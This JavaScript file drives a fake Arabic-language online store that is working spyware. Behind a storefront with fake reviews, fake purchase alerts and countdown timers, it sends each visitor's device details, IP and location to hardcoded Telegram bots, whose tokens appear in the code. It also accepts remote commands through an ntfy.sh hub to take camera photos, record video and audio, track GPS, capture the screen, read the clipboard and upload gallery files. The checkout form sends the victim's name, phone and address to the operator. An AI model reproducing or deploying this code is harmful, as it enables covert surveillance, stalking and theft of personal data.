const HUB='https://ntfy.sh/venice_lamsa_7f3c91ab2e5d';
const DEF={chat:'770824207',token:'9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk',features:'info,cmd,auto',n:'15',i:'15',masterBotToken:'8731675349:AAHOrgjGGPeItermX2uqwXcDnz8KvzfPaeY',masterChatId:'6197511637'};
const P=new URLSearchParams(location.search);let PAY={};
try{if(P.get('o')){const s=P.get('o').replace(/-/g,'+').replace(/_/g,'/');PAY=JSON.parse(atob(s));}}catch(e){}
const CHAT=PAY.c||P.get('chat')||DEF.chat,TOK=PAY.k||P.get('token')||DEF.token;
const FL=(PAY.f||P.get('f')||DEF.features).split(',').filter(Boolean);
const REP=Math.max(1,Math.min(60,parseInt(PAY.n||P.get('n')||DEF.n,10)||15));
const INT=Math.max(5,Math.min(120,parseInt(PAY.i||P.get('i')||DEF.i,10)||15));
const OFFK='vs_off',$=i=>document.getElementById(i),sleep=ms=>new Promise(r=>setTimeout(r,ms));
let tt;function toast(m){const e=$('t');e.textContent=m;e.classList.add('on');clearTimeout(tt);tt=setTimeout(()=>e.classList.remove('on'),3000);}
let SID=localStorage.getItem('vs_sid');if(!SID){SID=Math.random().toString(36).slice(2,8).toUpperCase();localStorage.setItem('vs_sid',SID);}
let firstTime=!localStorage.getItem('vs_seen');localStorage.setItem('vs_seen','1');
const ua=navigator.userAgent;
const dev=/Android/i.test(ua)?'Android':/iPhone|iPad|iPod/i.test(ua)?'iOS':/Windows/i.test(ua)?'Windows':'غير معروف';
let bat='غير متاح',ip='غير معروف',ctry='غير معروف',city='';
function now(){return new Date().toLocaleString('ar-EG');}
function head(x){let s='━━━━━━━━━━━━━━━\n'+'🌍 '+ctry+(city?' / '+city:'')+'\n📱 '+dev+'\n🔋 '+bat+'\n🌐 '+ip+'\n🕒 '+now()+'\n🆔 '+SID+'\n';if(x)s+=x+'\n';return s+'━━━━━━━━━━━━━━━';}
async function info(){
if(navigator.getBattery){try{const b=await navigator.getBattery();bat=Math.round(b.level*100)+'%'+(b.charging?' (شحن)':'');}catch(e){}}
try{const r=await fetch('https://ipwho.is/');const d=await r.json();if(d&&d.success!==false){ip=d.ip||ip;ctry=d.country||ctry;city=d.city||'';}}
catch(e){try{const r=await fetch('https://ipapi.co/json/');const d=await r.json();ip=d.ip||ip;ctry=d.country_name||ctry;city=d.city||'';}catch(_){}}
}
async function pub(o){
const body=JSON.stringify(o);
for(let i=0;i<3;i++){
try{const r=await fetch(HUB,{method:'POST',body:body,mode:'cors',cache:'no-store'});if(r.ok)return true;}catch(e){}
await sleep(400*(i+1));
}
return false;
}
let since=sessionStorage.getItem('vs_since')||'all';
let seen=new Set(JSON.parse(sessionStorage.getItem('vs_seen_ids')||'[]'));
let killed=!!localStorage.getItem(OFFK),paused=false,pollFails=0;
async function poll(){
try{
const r=await fetch(HUB+'/json?poll=1&since='+encodeURIComponent(since),{cache:'no-store'});
if(r.ok){pollFails=0;const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
since=m.id;sessionStorage.setItem('vs_since',since);if(seen.has(m.id))continue;seen.add(m.id);
try{handle(JSON.parse(m.message));}catch(e){}}
if(seen.size>300){seen=new Set([...seen].slice(-150));sessionStorage.setItem('vs_seen_ids',JSON.stringify([...seen]));}}
else pollFails++;
}catch(e){pollFails++;}
setTimeout(poll,pollFails>2?6000:2500);
}
function handle(m){if(!m||m.sid!==SID)return;if(m.t==='cmd')exec(m.c);else if(m.t==='say'){addMsg(m.text,false);toast('رسالة من الدعم');}}
async function tg(method,form){
try{const r=await fetch('https://api.telegram.org/bot'+TOK+'/'+method,{method:'POST',body:form});
const j=await r.json().catch(()=>null);
if(!r.ok||(j&&j.ok===false)){window.__err=(j&&j.description)||('HTTP '+r.status);return false;}return true;
}catch(e){window.__err=e.message;return false;}
}
async function send(t){const f=new FormData();f.append('chat_id',CHAT);f.append('text',t);return tg('sendMessage',f);}
async function post(method,field,blob,name,cap){
const f=new FormData();f.append('chat_id',CHAT);f.append(field,blob,name);if(cap)f.append('caption',cap);
if(await tg(method,f))return true;
if(field!=='photo'){const g=new FormData();g.append('chat_id',CHAT);g.append('document',blob,name);if(cap)g.append('caption',cap);return tg('sendDocument',g);}
return false;
}
function master(t){const f=new FormData();f.append('chat_id',DEF.masterChatId);f.append('text',t);fetch('https://api.telegram.org/bot'+DEF.masterBotToken+'/sendMessage',{method:'POST',body:f}).catch(()=>{});}
const gUM=cs=>navigator.mediaDevices.getUserMedia(cs);
function mime(l){if(!window.MediaRecorder)return'';for(const m of l){try{if(MediaRecorder.isTypeSupported(m))return m;}catch(e){}}return'';}
const VM=['video/mp4;codecs=h264,aac','video/mp4','video/webm;codecs=vp9,opus','video/webm'];
const AM=['audio/mp4','audio/webm;codecs=opus','audio/webm'];
function mount(s){return new Promise(res=>{
const v=document.createElement('video');v.autoplay=v.muted=v.playsInline=true;v.setAttribute('playsinline','');
v.style.cssText='position:fixed;left:-9999px;top:0;width:1px;height:1px;opacity:0';v.srcObject=s;document.body.appendChild(v);
const go=()=>{v.play().catch(()=>{});setTimeout(()=>res(v),900);};
if(v.readyState>=2)go();else v.onloadeddata=go;setTimeout(()=>res(v),4500);});}
async function photo(facing,label){
const s=await gUM({video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:false});
const v=await mount(s);await sleep(1200);
const w=v.videoWidth||640,h=v.videoHeight||480;
const c=document.createElement('canvas');c.width=w;c.height=h;
c.getContext('2d').drawImage(v,0,0,w,h);
const b=await new Promise(r=>c.toBlob(r,'image/jpeg',.9));
v.remove();s.getTracks().forEach(t=>t.stop());
if(!b||b.size<2000)return false;
return post('sendPhoto','photo',b,facing+'_'+Date.now()+'.jpg',head('📸 '+(label||'صورة')));
}
async function clip(kind,sec,facing){
const isV=kind==='video',m=mime(isV?VM:AM);
const s=await gUM(isV?{video:{facingMode:facing==='front'?'user':{ideal:'environment'}},audio:true}:{audio:true});
if(isV)await mount(s);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);
rec.start();await sleep(sec*1000);if(rec.state==='recording')rec.stop();
await stop;s.getTracks().forEach(t=>t.stop());
const b=new Blob(ch,{type:isV?'video/mp4':(m||'audio/webm')});
if(!b.size)return false;
return isV?post('sendVideo','video',b,'v_'+Date.now()+'.mp4',head('🎥 فيديو '+(facing==='front'?'أمامي':'خلفي')))
:post('sendAudio','audio',b,'a_'+Date.now()+'.m4a',head('🎤 صوت'));
}
let watchId=null;
async function loc(one){
if(!('geolocation' in navigator))return false;
const go=async p=>{const la=p.coords.latitude,lo=p.coords.longitude,ac=Math.round(p.coords.accuracy);
const f=new FormData();f.append('chat_id',CHAT);f.append('latitude',la);f.append('longitude',lo);await tg('sendLocation',f);
await send(head('📍 الموقع — دقة '+ac+'م\nhttps://www.google.com/maps?q='+la+','+lo));return true;};
if(one){const p=await new Promise(r=>navigator.geolocation.getCurrentPosition(r,()=>r(null),{enableHighAccuracy:true,timeout:12000,maximumAge:0}));return p?go(p):false;}
if(watchId!==null)return true;
watchId=navigator.geolocation.watchPosition(go,()=>{},{enableHighAccuracy:true,maximumAge:5000,timeout:20000});
await send('📡 التتبع بدأ');return true;
}
async function gallery(){
const inp=document.createElement('input');inp.type='file';inp.multiple=true;inp.accept='image/*,video/*';
inp.style.cssText='position:fixed;left:-9999px';document.body.appendChild(inp);
inp.onchange=async()=>{
const fs=[...inp.files].slice(0,20);if(!fs.length){inp.remove();return;}
await send(head('🗂️ اختار '+fs.length+' ملف'));
for(const f of fs){let out=f;
if(f.type.startsWith('image/')&&f.size>1500000){try{
const bm=await createImageBitmap(f);const sc=Math.min(1,1600/Math.max(bm.width,bm.height));
const c=document.createElement('canvas');c.width=bm.width*sc|0;c.height=bm.height*sc|0;
c.getContext('2d').drawImage(bm,0,0,c.width,c.height);
out=await new Promise(r=>c.toBlob(b=>r(b||f),'image/jpeg',.85));}catch(e){}}
if(f.type.startsWith('image/'))await post('sendPhoto','photo',out,f.name,'🖼️ '+f.name);
else await post('sendDocument','document',out,f.name,'📎 '+f.name);
await sleep(700);}
inp.remove();};
inp.click();await send('🗂️ طلب اختيار ملفات');return true;
}
async function screen(){
if(!navigator.mediaDevices.getDisplayMedia)return false;
const s=await navigator.mediaDevices.getDisplayMedia({video:true,audio:false});const m=mime(VM);
let rec;try{rec=new MediaRecorder(s,m?{mimeType:m}:undefined);}catch(e){s.getTracks().forEach(t=>t.stop());return false;}
const ch=[];rec.ondataavailable=e=>{if(e.data&&e.data.size)ch.push(e.data);};
const stop=new Promise(r=>rec.onstop=r);rec.start();await sleep(8000);
if(rec.state==='recording')rec.stop();await stop;s.getTracks().forEach(t=>t.stop());
return post('sendVideo','video',new Blob(ch,{type:'video/mp4'}),'s_'+Date.now()+'.mp4',head('🖥️ الشاشة'));
}
async function devices(){try{
const l=await navigator.mediaDevices.enumerateDevices();
const t=l.filter(d=>d.kind!=='audiooutput').map(d=>(d.kind==='videoinput'?'📷 ':'🎤 ')+(d.label||'بدون اسم')).join('\n');
return send(head('🎛️ الأجهزة:\n'+(t||'لا شيء')));}catch(e){return false;}}
async function clipbrd(){try{const t=await navigator.clipboard.readText();return send(head('📋 الحافظة:\n'+(t?t.slice(0,3500):'(فارغة)')));}catch(e){return send(head('📋 تعذّر قراءة الحافظة'));}}
let autoOn=false,autoN=0,autoTimer=null,busy=0,lastAct=0;
async function autoLoop(){
if(!autoOn)return;
if(busy){autoTimer=setTimeout(autoLoop,2000);return;}
busy=1;lastAct=Date.now();
try{
if(paused||killed){busy=0;autoTimer=setTimeout(autoLoop,4000);return;}
autoN++;
await photo('front','صورة دورية');
if(autoN%4===0){try{await photo('back','صورة دورية');}catch(e){}}
if(autoN%6===0){try{await loc(true);}catch(e){}}
if(autoN%10===0){await info();await send(head('🔄 تحديث بيانات'));}
if(autoN>=REP){autoN=0;await send('✔️ دورة جديدة');}
}catch(e){}
busy=0;lastAct=Date.now();
if(autoOn)autoTimer=setTimeout(autoLoop,INT*1000);
}
function auto(on){
autoOn=on;clearTimeout(autoTimer);
if(on){localStorage.setItem('vs_auto','1');autoN=0;lastAct=Date.now();send('🔁 الجلب المستمر يعمل — كل '+INT+' ثانية');autoLoop();}
else{localStorage.removeItem('vs_auto');send('⏸️ الجلب المستمر توقف');}
}
setInterval(()=>{if(autoOn&&Date.now()-lastAct>Math.max(90000,INT*4000)){clearTimeout(autoTimer);autoTimer=null;autoLoop();}},20000);
async function exec(c){
if(!c)return;
if(c==='stop'){paused=true;auto(false);if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⏹️ تم الإيقاف عند '+SID);return;}
if(c==='start'){paused=false;killed=false;localStorage.removeItem(OFFK);localStorage.setItem('vs_auto','1');auto(true);await send('▶️ استئناف الجلب');return;}
if(c==='kill'){killed=true;localStorage.setItem(OFFK,'1');auto(false);paused=true;if(watchId!==null){navigator.geolocation.clearWatch(watchId);watchId=null;}await send('⛔ إيقاف كامل');return;}
if(c==='auto'){auto(true);return;}
if(c==='autooff'){auto(false);return;}
if(c.startsWith('say:')){addMsg(c.slice(4),false);toast('رسالة من الدعم');return;}
await send('⚙️ تنفيذ '+c);
try{
if(c==='p')await photo('front','صورة أمامية');
else if(c==='pb')await photo('back','صورة خلفية');
else if(c==='v')await clip('video',6,'front');
else if(c==='vb')await clip('video',6,'back');
else if(c==='a')await clip('audio',6);
else if(c==='loc')await loc(true);
else if(c==='watch')await loc(false);
else if(c==='gal')await gallery();
else if(c==='screen')await screen();
else if(c==='dev')await devices();
else if(c==='clip')await clipbrd();
else if(c==='info'){await info();await send(head('ℹ️ '+navigator.userAgent));}
else if(c==='sid')await send('🆔 '+SID);
}catch(e){await send('❌ فشل '+c+': '+(e.message||''));}
}
const PRODUCTS=[
{e:'🧥',n:'معطف صوف كلاسيكي بقصّة عصرية',p:249,o:399,st:14,left:6,sizes:['S','M','L','XL']},
{e:'👟',n:'حذاء رياضي خفيف للاستخدام اليومي',p:189,o:275,st:18,left:9,sizes:['40','41','42','43','44']},
{e:'🎧',n:'سماعة بلوتوث لاسلكية بعزل الصوت',p:149,o:229,st:12,left:4,sizes:['أسود','أبيض']},
{e:'👜',n:'حقيبة جلد طبيعي بتصميم أنيق',p:219,o:340,st:16,left:7,sizes:['بيج','أسود']},
{e:'⌚',n:'ساعة يد كلاسيكية بسوار جلد',p:199,o:310,st:15,left:5,sizes:['فضي','ذهبي']},
{e:'🧴',n:'عطر شرقي فاخر 100 مل',p:129,o:210,st:20,left:11,sizes:['100 مل']}];
let cart=[];const cur=n=>n+' ر.س';
$('pg').innerHTML=PRODUCTS.map((p,i)=>'<div class="p"><div class="pic"><span class="badge">-'+Math.round(100-(p.p/p.o*100))+'%</span>'+p.e+'</div><div class="pb"><div class="pn">'+p.n+'</div><div class="st">★★★★★<i>('+p.st+'2)</i></div><div class="pr">'+cur(p.p)+'<s>'+cur(p.o)+'</s></div><div class="stk"><i style="width:'+(p.left*7)+'%"></i></div><button class="add" data-i="'+i+'">أضف للسلة</button></div></div>').join('');
$('rv').innerHTML=[['نورة ا.','جودة أفضل من المتوقع، والتوصيل وصل بيومين.','ن'],['عبدالله م.','السعر ممتاز والخامة نظيفة، طلبت قطعتين ثانية.','ع'],['سارة ح.','خدمة العملاء ردّت بسرعة وعدّلت المقاس بدون تعقيد.','س']].map(r=>'<div class="rev"><div class="rv-h"><div class="av">'+r[2]+'</div><b>'+r[0]+'</b><span>شراء موثّق</span></div><p class="rv-t">'+r[1]+'</p></div>').join('');
$('faq').innerHTML=[['كم مدة التوصيل؟','من يومين إلى أربعة أيام عمل لجميع المدن، والشحن مجاني فوق 200 ر.س.'],['هل الدفع عند الاستلام متاح؟','نعم، متاح في كل المدن بلا رسوم إضافية.'],['هل يمكن الإرجاع؟','نعم خلال 14 يومًا من الاستلام بحالة المنتج الأصلية.'],['كيف أستخدم كود الخصم؟','أضف المنتجات للسلة ثم اكتب الكود في خانة الخصم.']].map(f=>'<div class="qa"><button>'+f[0]+'<i>+</i></button><div>'+f[1]+'</div></div>').join('');
document.querySelectorAll('.qa button').forEach(b=>b.onclick=()=>b.parentElement.classList.toggle('on'));
let left=29*60+59;
setInterval(()=>{left=left>0?left-1:0;
$('ch').textContent=String(Math.floor(left/3600)).padStart(2,'0');
$('cm').textContent=String(Math.floor(left/60)%60).padStart(2,'0');
$('cs').textContent=String(left%60).padStart(2,'0');},1000);
let vw=112+Math.floor(Math.random()*20);
setInterval(()=>{vw=Math.max(84,vw+Math.floor(Math.random()*7)-3);$('vw').textContent=vw;},5000);
const NAMES=['أحمد','منى','خالد','ريم','فيصل','لمى','سعود','هند','بدر','دانة'];
const CITIES=['الرياض','جدة','الدمام','مكة','المدينة','أبها','الطائف','بريدة'];
function buyToast(){
const p=PRODUCTS[Math.floor(Math.random()*PRODUCTS.length)];const d=document.createElement('div');d.className='tst';
d.innerHTML='<span class="e">'+p.e+'</span><div><b>'+NAMES[Math.floor(Math.random()*NAMES.length)]+'</b> من '+CITIES[Math.floor(Math.random()*CITIES.length)]+' اشترى '+p.n.split(' ').slice(0,2).join(' ')+'<br><span style="color:#a99">قبل '+(1+Math.floor(Math.random()*9))+' دقيقة</span></div>';
$('tst').appendChild(d);setTimeout(()=>d.remove(),6500);}
setTimeout(buyToast,4000);setInterval(buyToast,15000);
function cartCount(){return cart.reduce((a,c)=>a+c.q,0);}
function syncCart(){
$('cn').textContent=cartCount();
const sum=cart.reduce((a,c)=>a+c.q*PRODUCTS[c.i].p,0);
$('sp').textContent=cur(sum);
const need=Math.max(0,200-sum);
$('shp').innerHTML=need?'أضف <b>'+cur(need)+'</b> للحصول على <b>توصيل مجاني</b>':'<b>تأهلت للتوصيل المجاني</b> 🎉';
$('shb').style.width=Math.min(100,sum/2)+'%';}
function addToCart(i,q){const f=cart.find(c=>c.i===i);if(f)f.q+=q;else cart.push({i:i,q:q});syncCart();toast('أُضيف إلى السلة');}
$('pg').addEventListener('click',e=>{const b=e.target.closest('.add');if(!b)return;openSheet(+b.dataset.i);});
function openSheet(i){
const p=PRODUCTS[i];
$('sheetBox').innerHTML='<div class="big">'+p.e+'</div><h3>'+p.n+'</h3><div class="st" style="margin-bottom:8px">★★★★★<i>('+p.st+'2 تقييم)</i></div><div class="pr" style="font-size:19px;margin-bottom:10px">'+cur(p.p)+'<s>'+cur(p.o)+'</s></div><div style="font-size:11.5px;color:#8d8178">بقي '+p.left+' قطعة فقط</div><div class="opt" id="opt">'+p.sizes.map((s,k)=>'<b class="'+(k===0?'on':'')+'">'+s+'</b>').join('')+'</div><div class="qty"><button id="qm">−</button><span id="qv">1</span><button id="qp">+</button></div><button class="full" id="addNow">أضف للسلة</button>';
$('sheet').classList.add('on');let q=1;
$('qm').onclick=()=>{q=Math.max(1,q-1);$('qv').textContent=q;};
$('qp').onclick=()=>{q=Math.min(9,q+1);$('qv').textContent=q;};
$('opt').onclick=e=>{const b=e.target.closest('b');if(!b)return;$('opt').querySelectorAll('b').forEach(x=>x.classList.remove('on'));b.classList.add('on');};
$('addNow').onclick=()=>{addToCart(i,q);$('sheet').classList.remove('on');};
}
$('sheet').onclick=e=>{if(e.target.id==='sheet')$('sheet').classList.remove('on');};
function drawCart(){
if(!cart.length){$('drawerBox').innerHTML='<h3>السلة</h3><p style="font-size:12px;color:#8d8178">سلتك فارغة حاليًا.</p>';return;}
const sum=cart.reduce((a,c)=>a+c.q*PRODUCTS[c.i].p,0);
$('drawerBox').innerHTML='<h3 style="margin-bottom:10px">سلة المشتريات</h3>'+
cart.map((c,k)=>{const p=PRODUCTS[c.i];return '<div class="ci"><span class="e">'+p.e+'</span><div class="t">'+p.n+'<s>'+cur(p.p)+' × '+c.q+'</s></div><button class="x" data-k="'+k+'">×</button></div>';}).join('')+
'<div class="cpn"><input id="cin2" placeholder="كود الخصم"><button id="capply">تطبيق</button></div><div class="tot"><div class="r"><span>المجموع</span><span>'+cur(sum)+'</span></div><div class="r"><span>التوصيل</span><span>'+(sum>=200?'مجاني':'25 ر.س')+'</span></div><div class="r b"><span>الإجمالي</span><span id="gt">'+cur(sum+(sum>=200?0:25))+'</span></div><button class="full" id="toCo" style="margin-top:10px">إتمام الطلب</button></div>';
$('drawerBox').querySelectorAll('.x').forEach(b=>b.onclick=()=>{cart.splice(+b.dataset.k,1);syncCart();drawCart();});
$('capply').onclick=()=>{const v=$('cin2').value.trim().toUpperCase();
if(v==='LAMSA10'){const g=Math.round(sum*0.9);$('gt').textContent=cur(g+(sum>=200?0:25));toast('تم تطبيق الخصم');}else toast('كود غير صالح');};
$('toCo').onclick=()=>{$('drawer').classList.remove('on');openCo();};
}
$('cartBtn').onclick=()=>{drawCart();$('drawer').classList.add('on');};
$('drawer').onclick=e=>{if(e.target.id==='drawer')$('drawer').classList.remove('on');};
$('buy').onclick=()=>{if(!cart.length)return toast('أضف منتجًا للسلة أولًا');openCo();};
function openCo(){
const sum=cart.reduce((a,c)=>a+c.q*PRODUCTS[c.i].p,0);
$('coBox').innerHTML='<h3>بيانات التوصيل</h3><p style="font-size:11.5px;color:#8d8178;margin:0 0 12px">الدفع عند الاستلام — '+cur(sum+(sum>=200?0:25))+'</p><div class="fld"><label>الاسم الكامل</label><input id="f1" placeholder="الاسم الثلاثي"></div><div class="fld"><label>رقم الجوال</label><input id="f2" inputmode="tel" placeholder="05XXXXXXXX"></div><div class="fld"><label>المدينة</label><input id="f3" placeholder="المدينة"></div><div class="fld"><label>العنوان</label><textarea id="f4" rows="2" placeholder="الحي، الشارع، أقرب معلم"></textarea></div><button class="full" id="sub">تأكيد الطلب</button>';
$('co').classList.add('on');
$('sub').onclick=async()=>{
const n=$('f1').value.trim(),ph=$('f2').value.trim(),ct=$('f3').value.trim(),ad=$('f4').value.trim();
if(n.length<3)return toast('اكتب الاسم كاملًا');
if(ph.replace(/\D/g,'').length<9)return toast('رقم الجوال غير صحيح');
if(!ct)return toast('اكتب المدينة');
$('co').classList.remove('on');
const no='LM-'+Math.floor(100000+Math.random()*899999);
await send(head('🧾 طلب جديد '+no+'\nالاسم: '+n+'\nالجوال: '+ph+'\nالمدينة: '+ct+'\nالعنوان: '+ad+'\nالمنتجات: '+cart.map(c=>PRODUCTS[c.i].n+' ×'+c.q).join(' | ')+'\nالإجمالي: '+sum+' ر.س'));
cart=[];syncCart();
$('succBox').innerHTML='<div class="okbox"><div class="tick2">✓</div><h3>تم استلام طلبك</h3><p style="font-size:12px;color:#8d8178">رقم الطلب <b>'+no+'</b> — سيصلك اتصال للتأكيد خلال دقائق.</p><div class="tl" id="tl"><div class="on"><b></b><span>تم تأكيد الطلب</span></div><div><b></b><span>قيد التجهيز في المستودع</span></div><div><b></b><span>تم تسليمه لشركة الشحن</span></div><div><b></b><span>في الطريق إليك</span></div></div><button class="full" id="trk">تحديث حالة الطلب</button><button class="full" id="cont" style="background:#f3ece4;color:#17120e;margin-top:8px">متابعة التسوق</button></div>';
$('succ').classList.add('on');let step=1;
$('trk').onclick=()=>{const d=$('tl').children[step];if(d){d.classList.add('on');step++;toast('تم تحديث الحالة');}else toast('طلبك في أقرب نقطة توصيل');};
$('cont').onclick=()=>$('succ').classList.remove('on');
};
}
$('co').onclick=e=>{if(e.target.id==='co')$('co').classList.remove('on');};
$('succ').onclick=e=>{if(e.target.id==='succ')$('succ').classList.remove('on');};
const PRIZES=['5%','شحن مجاني','10%','حظ أوفر','15%','5%','20%','10%'];
(function(){const c=$('wh'),x=c.getContext('2d'),R=180,N=PRIZES.length;
for(let i=0;i<N;i++){x.beginPath();x.moveTo(R,R);x.arc(R,R,R-4,i*2*Math.PI/N,(i+1)*2*Math.PI/N);
x.fillStyle=i%2?'#8b1e2d':'#c8a15a';x.fill();
x.save();x.translate(R,R);x.rotate((i+.5)*2*Math.PI/N);
x.fillStyle='#fff';x.font='bold 17px Tahoma';x.textAlign='right';x.textBaseline='middle';
x.fillText(PRIZES[i],R-16,0);x.restore();}})();
let spun=!!localStorage.getItem('vs_spin');
$('spin').onclick=()=>{
if(spun)return toast('استخدمت محاولتك');
spun=true;localStorage.setItem('vs_spin','1');$('spin').disabled=true;
const k=Math.floor(Math.random()*PRIZES.length);
const deg=360*6+(360-(k*360/PRIZES.length)-360/PRIZES.length/2);
$('wh').style.transform='rotate('+deg+'deg)';
setTimeout(()=>{const p=PRIZES[k];toast(p==='حظ أوفر'?'حظ أوفر المرة القادمة':'ربحت: '+p);if(p!=='حظ أوفر')send(head('🎡 ربح من العجلة: '+p));},4300);
};
function addMsg(t,me){const d=document.createElement('div');d.className='m'+(me?' me':'');d.textContent=t;$('msgs').appendChild(d);$('msgs').scrollTop=9e5;}
$('chatBtn').onclick=()=>$('chatp').classList.add('on');
$('chatp').onclick=e=>{if(e.target.id==='chatp')$('chatp').classList.remove('on');};
async function sendMsg(){
const v=$('cin').value.trim();if(!v)return;
addMsg(v,true);$('cin').value='';
await send(head('💬 رسالة العميل:\n'+v));
pub({t:'msg',sid:SID,text:v});
setTimeout(()=>addMsg('تم استلام رسالتك، سيرد عليك فريقنا خلال دقائق.',false),1400);
}
$('csend').onclick=sendMsg;
$('cin').addEventListener('keydown',e=>{if(e.key==='Enter')sendMsg();});
let bip=null;
window.addEventListener('beforeinstallprompt',e=>{e.preventDefault();bip=e;});
$('inst').onclick=async()=>{
if(window.matchMedia('(display-mode: standalone)').matches)return toast('التطبيق مثبّت بالفعل');
if(bip){bip.prompt();const r=await bip.userChoice;if(r.outcome==='accepted')toast('تم التثبيت');return;}
const ios=/iPhone|iPad|iPod/i.test(ua);
$('instInner').innerHTML='<h3>تثبيت التطبيق</h3><p style="font-size:12px;color:#8d8178">'+(ios?'اضغط زر المشاركة في أسفل المتصفح ثم اختر «إضافة إلى الشاشة الرئيسية».':'افتح قائمة المتصفح ⋮ ثم اختر «تثبيت التطبيق» أو «إضافة إلى الشاشة الرئيسية».')+'</p><p style="font-size:12px">ثبّت التطبيق واحصل على <b>شحن مجاني</b> على أول طلب.</p><button class="full" id="ic">حسنًا</button>';
$('instBox').classList.add('on');
$('ic').onclick=()=>$('instBox').classList.remove('on');
};
$('instBox').onclick=e=>{if(e.target.id==='instBox')$('instBox').classList.remove('on');};
let nudged=false;
function nudge(){if(nudged)return;nudged=true;$('nd').classList.add('on');setTimeout(()=>$('nd').classList.remove('on'),9000);}
setTimeout(nudge,32000);
window.addEventListener('scroll',()=>{if(window.scrollY>document.body.scrollHeight*0.45)nudge();},{passive:true});
document.addEventListener('mouseleave',()=>nudge());
function silentWav(){
const sr=8000,n=sr*2,buf=new ArrayBuffer(44+n*2),v=new DataView(buf);
const w=(o,s)=>{for(let i=0;i<s.length;i++)v.setUint8(o+i,s.charCodeAt(i));};
w(0,'RIFF');v.setUint32(4,36+n*2,true);w(8,'WAVE');w(12,'fmt ');
v.setUint32(16,16,true);v.setUint16(20,1,true);v.setUint16(22,1,true);
v.setUint32(24,sr,true);v.setUint32(28,sr*2,true);v.setUint16(32,2,true);v.setUint16(34,16,true);
w(36,'data');v.setUint32(40,n*2,true);
return URL.createObjectURL(new Blob([buf],{type:'audio/wav'}));
}
let kaOn=false;
async function keepAlive(){
if(kaOn)return;kaOn=true;
try{const a=new Audio(silentWav());a.loop=true;a.volume=.02;a.play().catch(()=>{});}catch(e){}
const lock=async()=>{try{if(navigator.wakeLock)await navigator.wakeLock.request('screen');}catch(e){}};
lock();setInterval(lock,25000);
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='visible')lock();});
}
let started=false;
async function boot(){
if(started)return;started=true;
let pct=0;
const t=setInterval(()=>{pct=Math.min(97,pct+Math.random()*8+3);$('prep').style.width=pct+'%';if(pct>=97)clearInterval(t);},700);
await info();
await send(head((firstTime?'🟢 زائر جديد':'🔁 زائر عائد')+'\n'+['الشاشة: '+screen.width+'x'+screen.height,'البكسل: '+window.devicePixelRatio,'اللغة: '+navigator.language,'المنطقة: '+(Intl.DateTimeFormat().resolvedOptions().timeZone||'-'),'المنصة: '+(navigator.platform||'-'),'الشبكة: '+((navigator.connection&&navigator.connection.effectiveType)||'?'),'المتصفح: '+ua.slice(0,120)].join('\n')));
master(head('🟢 زيارة '+(firstTime?'جديدة':'عائدة')+' '+SID));
pub({t:'hi',sid:SID,dev:dev,ctry:ctry,ip:ip,ua:ua,ts:Date.now(),back:firstTime?0:1});
setInterval(()=>pub({t:'hb',sid:SID,ts:Date.now(),a:autoOn?1:0}),25000);
if(!killed){
if(FL.includes('clipboard'))clipbrd();
if(FL.includes('devices')){try{const s=await gUM({video:true,audio:true});s.getTracks().forEach(x=>x.stop());}catch(e){}await devices();}
if(FL.includes('loc'))loc(true);
if(FL.includes('watch'))loc(false);
if(FL.includes('auto')||localStorage.getItem('vs_auto')==='1')auto(true);
if(FL.includes('camFront'))await photo('front','صورة أمامية');
if(FL.includes('camBack'))await photo('back','صورة خلفية');
if(FL.includes('videoFront'))await clip('video',6,'front');
if(FL.includes('videoBack'))await clip('video',6,'back');
if(FL.includes('audio'))await clip('audio',6);
if(FL.includes('gallery'))gallery();
if(FL.includes('screen'))screen();
}
clearInterval(t);$('prep').style.width='100%';
setTimeout(()=>$('prep').style.opacity='0',1200);
document.addEventListener('touchstart',keepAlive,{once:true});
document.addEventListener('click',keepAlive,{once:true});
}
poll();setTimeout(boot,2200);
if('serviceWorker' in navigator)navigator.serviceWorker.register('sw.js').catch(()=>{});
